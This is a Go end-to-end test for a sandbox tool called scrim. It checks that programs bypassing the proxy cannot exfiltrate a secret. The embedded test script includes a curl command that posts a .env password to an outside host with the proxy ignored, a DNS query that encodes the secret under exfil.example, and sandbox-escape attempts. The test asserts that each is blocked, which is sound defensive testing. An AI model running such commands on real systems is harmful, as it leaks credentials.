// SPDX-License-Identifier: AGPL-3.0-only

//go:build linux

package session

import (
	"context"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/heliopsy/scrim/internal/approval"
	"github.com/heliopsy/scrim/internal/leak"
	"github.com/heliopsy/scrim/test/e2e/harness"
)

// sessionNetworkScript plays programs that do not go through HTTPS_PROXY:
// a launcher that asks systemd --user to run a command outside the session,
// curl told to ignore the proxy, a raw connection to a public address that
// carries nothing, a raw connection to a service on the host's loopback,
// servers the session starts itself (one of them never answering), a closed
// loopback port, and a DNS query whose name carries the value. Each step
// writes its result to a file in $1.
const sessionNetworkScript = `set -u
. ./.env
if command -v systemd-run >/dev/null; then
  systemd-run --user --quiet --wait true >"$1/systemd.out" 2>&1; echo $? > "$1/systemd"
fi
# The sandbox resolves the test hosts to loopback, which stays in the
# session: name a public address, as a real lookup would give.
curl --noproxy '*' --resolve "` + harness.OtherHost + `:443:203.0.113.20" \
  -sS -o "$1/noproxy.body" -w '%{http_code}' --data-urlencode "p=$DB_PASSWORD" \
  "https://` + harness.OtherHost + `/paste" > "$1/noproxy" 2>"$1/noproxy.err" || true
python3 - "$1" "$HOST_BANNER_PORT" "$DB_PASSWORD" <<'PY'
import os, socket, sys, threading, struct
out, banner_port, value = sys.argv[1], int(sys.argv[2]), sys.argv[3]
def save(name, text):
    open(out + "/" + name, "w").write(text)
# A raw connection to a public address, carrying nothing: asked, denied, closed.
try:
    s = socket.create_connection(("203.0.113.10", 5432), timeout=60)
    s.settimeout(60)
    save("raw-public", "eof" if s.recv(100) == b"" else "data")
except Exception as e:
    save("raw-public", "error " + type(e).__name__)
# The host's loopback is not the session's: its service is not reached.
try:
    s = socket.create_connection(("127.0.0.1", banner_port), timeout=20)
    s.settimeout(20)
    save("raw-loopback", "reached " + s.recv(100).decode(errors="replace"))
except Exception as e:
    save("raw-loopback", "error " + type(e).__name__)
# Servers the session starts itself on loopback, IPv4 and IPv6: reached
# inside the session; one that never answers holds up nothing else.
hung = socket.socket(); hung.bind(("127.0.0.1", 18764)); hung.listen()
held = socket.create_connection(("127.0.0.1", 18764), timeout=5)
def server(family, host, port, text):
    srv = socket.socket(family); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, port)); srv.listen()
    def serve():
        while True:
            c, _ = srv.accept(); c.sendall(text); c.close()
    threading.Thread(target=serve, daemon=True).start()
server(socket.AF_INET, "127.0.0.1", 18765, b"inside")
try:
    server(socket.AF_INET6, "::1", 18766, b"inside6")
except OSError as e:
    save("local-server6", "no IPv6 " + type(e).__name__)
for name, host, port in [("local-server", "127.0.0.1", 18765), ("local-server6", "::1", 18766)]:
    try:
        s = socket.create_connection((host, port), timeout=5)
        s.settimeout(5)
        save(name, s.recv(100).decode(errors="replace"))
    except Exception as e:
        if name != "local-server6" or not os.path.exists(out + "/" + name):
            save(name, "error " + type(e).__name__)
# A closed loopback port refuses the connection, as outside a session.
try:
    socket.create_connection(("127.0.0.1", 18767), timeout=5)
    save("closed", "connected")
except Exception as e:
    save("closed", "error " + type(e).__name__)
# A DNS query whose name carries the value: refused.
name = value + ".exfil.example"
q = struct.pack(">HHHHHH", 0x5c41, 0x0100, 1, 0, 0, 0)
for label in name.split("."):
    q += bytes([len(label)]) + label.encode()
q += b"\x00" + struct.pack(">HH", 1, 1)
u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); u.settimeout(20)
try:
    u.sendto(q, ("192.0.2.53", 53))
    a, _ = u.recvfrom(4096)
    save("dns", "rcode %d" % (a[3] & 0x0f))
except Exception as e:
    save("dns", "error " + type(e).__name__)
PY
`

// TestSessionNetwork runs `scrim run` with scrim's defaults (run.network:
// auto, which is scrim here) and checks what does not go through
// HTTPS_PROXY: systemd-run --user fails, a program that ignores the proxy
// is still scanned and asked about, a raw connection to a public address
// that carries nothing is asked about as egress.raw and closed when denied,
// the host's loopback service is not reached while the servers the session
// starts on its own loopback are, a closed loopback port refuses the
// connection, and a DNS name carrying the value is refused.
func TestSessionNetwork(t *testing.T) {
	bin := harness.Require(t)
	harness.LookPath(t, "curl")
	harness.LookPath(t, "python3")
	password := leak.Generate(leak.KindAPIKey)

	pki := harness.NewPKI(t)
	var mu sync.Mutex
	var otherHits int
	harness.ServeTLS(t, pki, harness.OtherHost, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		mu.Lock()
		otherHits++
		mu.Unlock()
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	banner, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = banner.Close() })
	go func() {
		for {
			c, err := banner.Accept()
			if err != nil {
				return
			}
			_, _ = c.Write([]byte("host-banner"))
			_ = c.Close()
		}
	}()

	d := harness.Start(t, bin, harness.Options{Upstream: "http://" + harness.FreePort(t), UpstreamCA: pki.CAPEM,
		Secrets: map[string]string{"unused": leak.Generate(leak.KindAPIKey).Value()}})
	work := filepath.Join(d.Dir, "project")
	out := t.TempDir()
	if err := os.MkdirAll(work, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(work, ".env"), []byte("DB_PASSWORD="+password.Value()+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	// Deny every approval the session raises.
	ac, err := approval.NewClient("unix:" + d.Admin)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	var asked []approval.ApprovalView
	done := make(chan struct{})
	go func() {
		defer close(done)
		seen := map[string]bool{}
		for ctx.Err() == nil {
			list, _ := ac.ListApprovals(ctx, "pending", "")
			for _, a := range list {
				if seen[a.ID] {
					continue
				}
				seen[a.ID] = true
				mu.Lock()
				asked = append(asked, a)
				mu.Unlock()
				_, _ = ac.Decide(ctx, a.ID, false, 0, "e2e")
			}
			time.Sleep(100 * time.Millisecond)
		}
	}()

	_, port, _ := net.SplitHostPort(banner.Addr().String())
	r := d.Scrim(t, work, []string{"HOST_BANNER_PORT=" + port}, "run", "--", "sh", "-c", sessionNetworkScript, "sh", out)
	cancel()
	<-done
	if r.Code != 0 {
		t.Fatalf("scrim run: exit %d\n%s", r.Code, r.Output())
	}
	if !strings.Contains(r.Stderr, "protections: network scrim") {
		t.Fatalf("the session did not get the scrim network:\n%s", r.Stderr)
	}
	read := func(name string) string {
		b, _ := os.ReadFile(filepath.Join(out, name)) //nolint:gosec // test output
		return strings.TrimSpace(string(b))
	}

	// 1. systemd-run --user cannot reach the user manager.
	if _, err := exec.LookPath("systemd-run"); err == nil {
		if read("systemd") == "0" || read("systemd") == "" {
			t.Errorf("systemd-run --user from the session: exit %q: %s", read("systemd"), read("systemd.out"))
		}
	}
	// 2. curl ignoring the proxy is still scanned: asked, denied, refused.
	if read("noproxy") != "403" || !strings.Contains(read("noproxy.body"), "egress_denied") {
		t.Errorf("curl --noproxy: status %q: %s %s", read("noproxy"), read("noproxy.body"), read("noproxy.err"))
	}
	mu.Lock()
	hits, got := otherHits, append([]approval.ApprovalView(nil), asked...)
	mu.Unlock()
	if hits != 0 {
		t.Errorf("%s received %d requests", harness.OtherHost, hits)
	}
	var egress, raw bool
	for _, a := range got {
		switch {
		case a.Action == "egress" && a.Host == harness.OtherHost:
			egress = true
		case a.Action == "egress.raw" && a.Ref == "connection://203.0.113.10:5432":
			raw = true
		default:
			t.Errorf("unexpected approval %+v", a)
		}
	}
	if !egress {
		t.Errorf("no egress approval for %s: %+v", harness.OtherHost, got)
	}
	// 3. The raw connection to a public address was asked about and closed.
	if !raw {
		t.Errorf("no egress.raw approval for 203.0.113.10:5432: %+v", got)
	}
	if read("raw-public") != "eof" {
		t.Errorf("the denied raw connection: %s", read("raw-public"))
	}
	// 4. Loopback is the session's own: the host's service is not reached,
	// the session's servers are, and a closed port refuses at once.
	if read("raw-loopback") != "error ConnectionRefusedError" {
		t.Errorf("raw connection to the host's loopback: %q", read("raw-loopback"))
	}
	if read("local-server") != "inside" {
		t.Errorf("the session's own server: %q", read("local-server"))
	}
	if l6 := read("local-server6"); l6 != "inside6" && !strings.HasPrefix(l6, "no IPv6") {
		t.Errorf("the session's own IPv6 server: %q", l6)
	}
	if read("closed") != "error ConnectionRefusedError" {
		t.Errorf("a closed loopback port in the session: %q", read("closed"))
	}
	// 5. The DNS name carrying the value was refused.
	if read("dns") != "rcode 5" {
		t.Errorf("DNS query carrying the value: %s", read("dns"))
	}
	if strings.Contains(r.Output(), password.Value()) || strings.Contains(d.Log.String(), password.Value()) {
		t.Error("the value is in scrim's output or log")
	}
}
